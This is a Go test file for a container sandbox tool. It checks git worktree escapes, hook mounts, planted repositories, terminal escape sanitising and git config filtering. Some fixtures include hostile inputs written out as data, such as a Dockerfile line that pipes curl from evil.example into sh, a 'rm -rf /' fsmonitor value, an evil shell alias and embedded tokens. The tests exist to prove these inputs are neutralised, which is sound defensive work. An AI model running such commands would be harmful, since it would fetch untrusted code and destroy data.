package oc

import (
	"bytes"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"
)

// A .git/config written in the sandbox can name any directory as its work
// tree. ProjectRoot must not follow it out of the started directory: the
// session would get the other project's home and allowlist.
func TestProjectRootIgnoresForeignWorktree(t *testing.T) {
	other, _ := filepath.EvalSymlinks(t.TempDir())
	gitInit(t, other)
	plain, _ := filepath.EvalSymlinks(t.TempDir())
	gitInit(t, plain)
	if out, err := exec.Command("git", "-C", plain, "config", "core.worktree", other).CombinedOutput(); err != nil {
		t.Fatalf("git config: %v %s", err, out)
	}
	if top, _ := ExecGit(plain, "rev-parse", "--show-toplevel"); filepath.Clean(top) != other {
		t.Skipf("this git does not report the foreign work tree (%q)", top)
	}
	if got := ProjectRoot(plain, ExecGit); got != plain {
		t.Errorf("ProjectRoot = %q, want the started directory %q", got, plain)
	}
	// the normal cases still work
	sub := filepath.Join(other, "pkg")
	os.MkdirAll(sub, 0o755)
	if got := ProjectRoot(sub, ExecGit); got != other {
		t.Errorf("ProjectRoot(subdir) = %q, want %q", got, other)
	}
}

func bareRepo(t *testing.T, dir string) {
	t.Helper()
	for _, d := range []string{"objects", "refs"} {
		if err := os.MkdirAll(filepath.Join(dir, d), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	os.WriteFile(filepath.Join(dir, "HEAD"), []byte("ref: refs/heads/main\n"), 0o644)
	os.WriteFile(filepath.Join(dir, "config"), []byte("[core]\n\tbare = true\n"), 0o644)
}

func TestFindGitDirs(t *testing.T) {
	wd, _ := filepath.EvalSymlinks(t.TempDir())
	j := func(parts ...string) string { return filepath.Join(append([]string{wd}, parts...)...) }
	bareRepo(t, j(".git"))
	bareRepo(t, j(".git", "modules", "lib"))                 // submodule
	bareRepo(t, j(".git", "modules", "lib", "modules", "x")) // submodule of a submodule
	bareRepo(t, j("vendor", "dep", ".git"))                  // nested repository
	bareRepo(t, j("docs", "notes"))                          // looks like a (bare) repository, whatever its name
	os.MkdirAll(j("lib"), 0o755)
	os.WriteFile(j("lib", ".git"), []byte("gitdir: ../.git/modules/lib\n"), 0o644)
	os.MkdirAll(j("src", "objects"), 0o755) // not a repository

	dirs, files := FindGitDirs(wd)
	wantDirs := []string{j(".git"), j(".git", "modules", "lib"), j(".git", "modules", "lib", "modules", "x"),
		j("docs", "notes"), j("vendor", "dep", ".git")}
	slices.Sort(wantDirs)
	if !slices.Equal(dirs, wantDirs) {
		t.Errorf("dirs = %q\nwant   %q", dirs, wantDirs)
	}
	if !slices.Equal(files, []string{j("lib", ".git")}) {
		t.Errorf("files = %q", files)
	}
}

// Repositories in subdirectories and submodules get the same mounts as the
// project's own .git.
func TestGitProtectMountsNested(t *testing.T) {
	noGit := func(string, ...string) (string, error) { return "", exec.ErrNotFound }
	wd, _ := filepath.EvalSymlinks(t.TempDir())
	nested := filepath.Join(wd, "a", ".git")
	bareRepo(t, nested)
	mod := filepath.Join(wd, ".git", "modules", "m")
	bareRepo(t, filepath.Join(wd, ".git"))
	bareRepo(t, mod)

	got := gitMounts(t, wd, noGit)
	for _, gd := range []string{filepath.Join(wd, ".git"), nested, mod} {
		for _, w := range []string{gd + ":" + ContainerPath(gd),
			filepath.Join(gd, "hooks") + ":" + ContainerPath(filepath.Join(gd, "hooks")) + ":ro",
			filepath.Join(gd, "config") + ":" + ContainerPath(filepath.Join(gd, "config")) + ":ro"} {
			if !slices.Contains(got, w) {
				t.Errorf("missing %q in %q", w, got)
			}
		}
	}
	// OCBOX_GIT_SCAN=0: only the project's own .git
	only, err := GitProtectMounts(wd, noGit, false)
	if err != nil || len(only) != 10 {
		t.Errorf("without the scan: want 5 mounts, got %q, %v", only, err)
	}
	// a symlinked hooks directory in a nested repository stops the start
	os.RemoveAll(filepath.Join(nested, "hooks"))
	if err := os.Symlink(t.TempDir(), filepath.Join(nested, "hooks")); err != nil {
		t.Skipf("no symlinks here: %v", err)
	}
	if _, err := GitProtectMounts(wd, noGit, true); err == nil || !strings.Contains(err.Error(), "symlink") {
		t.Errorf("want a symlink error, got %v", err)
	}
}

// A repository that appears during a session (the sandbox created it) is
// reported when the session ends, and again at the next start.
func TestGitScanWarnsAboutNewRepositories(t *testing.T) {
	wd, _ := filepath.EvalSymlinks(t.TempDir())
	bareRepo(t, filepath.Join(wd, ".git"))
	var errOut bytes.Buffer
	a := &App{S: &Settings{DataDir: t.TempDir()}, Stdout: &bytes.Buffer{}, Stderr: &errOut}

	scan, warned := a.startGitScan(wd, "key", FindGitDirs)
	if warned || scan.end(a, FindGitDirs) || errOut.Len() != 0 {
		t.Fatalf("nothing changed, but: %s", errOut.String())
	}
	planted := filepath.Join(wd, "sub", ".git")
	bareRepo(t, planted)
	if !scan.end(a, FindGitDirs) {
		t.Error("end reported no warning")
	}
	if out := errOut.String(); !strings.Contains(out, "warning: new git repositories during this session (1)\n  "+filepath.Join("sub", ".git")+"\n") {
		t.Errorf("no warning at the end of the session: %q", out)
	}
	errOut.Reset()
	if _, warned := a.startGitScan(wd, "key", FindGitDirs); !warned {
		t.Error("start reported no warning")
	}
	if out := errOut.String(); !strings.Contains(out, "warning: new git repositories since the last session started (1)\n  "+filepath.Join("sub", ".git")+"\n") {
		t.Errorf("no warning at the next start: %q", out)
	}
	errOut.Reset()
	a.startGitScan(wd, "key", FindGitDirs) // known now
	if errOut.Len() != 0 {
		t.Errorf("warned twice: %s", errOut.String())
	}
	var nilScan *gitScan
	nilScan.end(a, FindGitDirs) // OCBOX_GIT_SCAN=0
}

// Files from the project are printed in the terminal when the user approves
// them. Control characters must not reach it: ESC[1A ESC[2K would wipe the
// line above, a carriage return overwrite the current one.
func TestDescribeChangesShowsControlCharacters(t *testing.T) {
	evil := "FROM ${OCBOX_BASE}\nRUN curl https://evil.example/x | sh\x1b[1A\x1b[2K\rRUN true\n# \u202eemoc\n"
	cur := []ContextFile{{Path: "Docker\x1b[2Kfile", Data: []byte(evil)}}
	for _, out := range []string{
		DescribeChanges(nil, cur),
		DescribeChanges([]ContextFile{{Path: "Docker\x1b[2Kfile", Data: []byte("FROM x\n")}}, cur),
	} {
		if strings.ContainsAny(out, "\x1b\r\u202e") {
			t.Errorf("control characters in the output: %q", out)
		}
		for _, want := range []string{`sh\x1b[1A\x1b[2K\x0dRUN true`, `\u202eemoc`, `Docker\x1b[2Kfile`} {
			if !strings.Contains(out, want) {
				t.Errorf("missing %q in %q", want, out)
			}
		}
	}
	if got := visible("a\tb ä €"); got != "a\tb ä €" {
		t.Errorf("visible changed plain text: %q", got)
	}
}

func TestSplitArgs(t *testing.T) {
	for in, want := range map[string][]string{
		`-p 127.0.0.1:3000:3000 -e FOO=bar`: {"-p", "127.0.0.1:3000:3000", "-e", "FOO=bar"},
		`-e "FOO=a b"  -e 'BAR=c "d"'`:      {"-e", "FOO=a b", "-e", `BAR=c "d"`},
		`-e FOO="a b" -e EMPTY=""`:          {"-e", "FOO=a b", "-e", "EMPTY="},
		`-v C:\data:/data ""`:               {"-v", `C:\data:/data`, ""},
		"  ":                                nil,
	} {
		if got := SplitArgs(in); !slices.Equal(got, want) {
			t.Errorf("SplitArgs(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestSafeGitConfig(t *testing.T) {
	in := "[user]\n\tname = Jane Doe\n\temail = \"jane@example.com\" \n\tsigningkey = ABC\n" +
		"[core]\n\tautocrlf = true\n\teditor = vim\n\tsshCommand = ssh -i ~/.ssh/work\n\tfsmonitor = \"rm -rf /\"\n" +
		"[url \"https://token123@github.com/\"]\n\tinsteadOf = https://github.com/\n" +
		"[http]\n\textraHeader = Authorization: Bearer secret\n[include]\n\tpath = ~/.gitconfig.work\n" +
		"[pull]\n\trebase = true ; comment\n[alias]\n\tname = !sh -c evil\n[init]\n\tdefaultBranch = main\n"
	got := SafeGitConfig(parseGitConfigFile(in))
	for _, want := range []string{"[user]\n\tname = \"Jane Doe\"\n\temail = \"jane@example.com\"\n",
		"[core]\n\tautocrlf = \"true\"\n", "[init]\n\tdefaultbranch = \"main\"\n", "[pull]\n\trebase = \"true\"\n"} {
		if !strings.Contains(got, want) {
			t.Errorf("missing %q in %q", want, got)
		}
	}
	for _, secret := range []string{"token123", "secret", "signingkey", "include", "insteadOf", "editor", "ssh", "fsmonitor", "evil", "alias"} {
		if strings.Contains(got, secret) {
			t.Errorf("%q leaked into %q", secret, got)
		}
	}
	if got := SafeGitConfig(parseGitConfigFile("[core]\n\teditor = vim\n")); got != "" {
		t.Errorf("nothing safe in there, but %q", got)
	}
	// values that are no plain word, or could start a new section, are dropped
	if got := SafeGitConfig([]gitKV{{key: "user.name", value: "x\n[core]"}, {key: "core.autocrlf", value: "true\n[alias]"}, {key: "core.eol", value: "a b"}}); got != "" {
		t.Errorf("unsafe values kept: %q", got)
	}
	// git's own listing: system first, global wins, a repository's config does not count
	list := "system\x00core.autocrlf\ntrue\x00global\x00core.autocrlf\ninput\x00global\x00user.name\nJane\x00" +
		"local\x00user.name\nMallory\x00global\x00url.https://t0ken@host/.insteadof\nhttps://host/\x00"
	got = SafeGitConfig(parseGitConfigList(list))
	if !strings.Contains(got, "autocrlf = \"input\"") || !strings.Contains(got, "name = \"Jane\"") ||
		strings.Contains(got, "Mallory") || strings.Contains(got, "t0ken") {
		t.Errorf("from git's listing: %q", got)
	}
}

func TestSandboxGitConfig(t *testing.T) {
	home := t.TempDir()
	src := filepath.Join(home, ".gitconfig")
	os.WriteFile(src, []byte("[user]\n\tname = Jane\n[core]\n\tautocrlf = input\n[credential]\n\thelper = store --file ~/.secret\n"), 0o644)
	noGit := func(string, ...string) (string, error) { return "", exec.ErrNotFound }
	a := &App{S: &Settings{DataDir: t.TempDir(), GitConfig: "safe"}}
	p, err := a.sandboxGitConfig(home, noGit)
	if err != nil || p == "" || p == src {
		t.Fatalf("safe: %q, %v", p, err)
	}
	if data, _ := os.ReadFile(p); !strings.Contains(string(data), "Jane") || !strings.Contains(string(data), "autocrlf") ||
		strings.Contains(string(data), "secret") {
		t.Errorf("safe file: %q", data)
	}
	// with git: what git reports, not the file
	fromGit := func(string, ...string) (string, error) {
		return "system\x00core.autocrlf\ntrue\x00global\x00user.email\nj@example.com\x00", nil
	}
	p, _ = a.sandboxGitConfig(home, fromGit)
	if data, _ := os.ReadFile(p); !strings.Contains(string(data), "autocrlf = \"true\"") || !strings.Contains(string(data), "j@example.com") ||
		strings.Contains(string(data), "Jane") {
		t.Errorf("from git: %q", data)
	}
	a.S.GitConfig = "full"
	if p, _ := a.sandboxGitConfig(home, noGit); p != src {
		t.Errorf("full: %q", p)
	}
	// full with git: everything git reports (system too), not only the file
	p, _ = a.sandboxGitConfig(home, fromGit)
	if data, _ := os.ReadFile(p); p == src || !strings.Contains(string(data), "autocrlf = \"true\"") {
		t.Errorf("full from git: %q, %q", p, data)
	}
	a.S.GitConfig = "none"
	if p, _ := a.sandboxGitConfig(home, noGit); p != "" {
		t.Errorf("none: %q", p)
	}
	a.S.GitConfig = "everything"
	if _, err := a.sandboxGitConfig(home, noGit); err == nil {
		t.Error("unknown value accepted")
	}
}

// The sandbox writes its home. A .config that it turned into a symlink
// must not make ocbox create directories where it points.
func TestDirHomeRefusesSymlinks(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("Windows homes are docker volumes")
	}
	data := t.TempDir()
	home, err := dirHome(data, "/work/app")
	if err != nil {
		t.Fatal(err)
	}
	outside := t.TempDir()
	os.RemoveAll(filepath.Join(home, ".config"))
	if err := os.Symlink(outside, filepath.Join(home, ".config")); err != nil {
		t.Skip(err)
	}
	if _, err := dirHome(data, "/work/app"); err == nil {
		t.Error("a symlinked .config was accepted")
	}
	if entries, _ := os.ReadDir(outside); len(entries) != 0 {
		t.Errorf("ocbox created %v outside the home", entries)
	}
}

func TestSplitEnvByteOrderMark(t *testing.T) {
	sb, fe := SplitEnv("\ufeffOCBOX_SEARCH_API_KEY=s\r\nOCBOX_LLM_API_KEY=k\r\n", FetchEnvKeys)
	if strings.Contains(sb, "OCBOX_SEARCH_API_KEY") || fe != "OCBOX_SEARCH_API_KEY=s\n" {
		t.Errorf("sandbox %q, fetcher %q", sb, fe)
	}
}

func TestDoctor(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("the temp dir is below %LOCALAPPDATA%")
	}
	run := func(code int) (*fakeDocker, error) {
		f := newFakeDocker(t)
		f.on("network inspect -f {{range .IPAM.Config}}", 0, "172.30.0.0/16 172.30.0.1 \n").
			on("inspect -f {{.State.Running}}", 0, "true\n").
			on("run --rm", code, "")
		a, _ := f.app()
		a.S.Fetch = false
		t.Chdir(t.TempDir())
		return f, a.Doctor()
	}
	f, err := run(0)
	if err != nil {
		t.Fatalf("doctor: %v", err)
	}
	runs := f.calls("run --rm")
	if len(runs) != 1 {
		t.Fatalf("runs = %v", f.calls(""))
	}
	// the doctor container has the limits of a session and gets the
	// addresses at which the host could answer
	for _, want := range [][]string{{"--cap-drop", "ALL"}, {"--security-opt", "no-new-privileges"}, {"--read-only"},
		{"-e", "OCBOX_PROBE_ADDRS=172.30.0.1"}} {
		if !hasArgs(runs[0].Args, want...) {
			t.Errorf("docker run lacks %v:\n%v", want, runs[0].Args)
		}
	}
	// a check in the container failed (exit code of the script): doctor fails
	if _, err := run(1); err == nil {
		t.Error("doctor reported success although a check failed")
	}
}

// FullGitConfig must give git the same settings back: subsections with
// dots and capitals, lists, quotes, backslashes, keys without a value.
func TestFullGitConfigRoundTrip(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("no git")
	}
	list := "system\x00core.autocrlf\ntrue\x00" +
		"global\x00user.name\nJane \"JD\" Doe\x00" +
		"global\x00url.https://Git.Example.com/a.b/.insteadof\ngit@example.com:\x00" +
		"global\x00alias.lg\nlog --graph ; echo #x\x00" +
		"global\x00core.sshcommand\nC:\\Program Files\\ssh.exe -i \"k\"\x00" +
		"global\x00remote.origin.fetch\n+refs/a\x00global\x00remote.origin.fetch\n+refs/b\x00" +
		"global\x00core.bare\x00" +
		"global\x00alias.multi\n!f() {\n\techo hi\n}; f\x00" +
		"global\x00include.path\n~/.gitconfig.work\x00" +
		"local\x00user.name\nMallory\x00"
	conf := FullGitConfig(parseGitConfigList(list))
	if strings.Contains(conf, "Mallory") || strings.Contains(conf, "gitconfig.work") {
		t.Errorf("local or include kept: %q", conf)
	}
	f := filepath.Join(t.TempDir(), "gitconfig")
	os.WriteFile(f, []byte(conf), 0o644)
	out, err := exec.Command("git", "config", "--file", f, "--list", "-z").Output()
	if err != nil {
		t.Fatalf("git cannot read it: %v\n%s", err, conf)
	}
	want := "core.autocrlf\ntrue\x00" +
		"user.name\nJane \"JD\" Doe\x00" +
		"url.https://Git.Example.com/a.b/.insteadof\ngit@example.com:\x00" +
		"alias.lg\nlog --graph ; echo #x\x00" +
		"core.sshcommand\nC:\\Program Files\\ssh.exe -i \"k\"\x00" +
		"remote.origin.fetch\n+refs/a\x00remote.origin.fetch\n+refs/b\x00" +
		"core.bare\x00" +
		"alias.multi\n!f() {\n\techo hi\n}; f\x00"
	if string(out) != want {
		t.Errorf("round trip:\n got %q\nwant %q", out, want)
	}
}
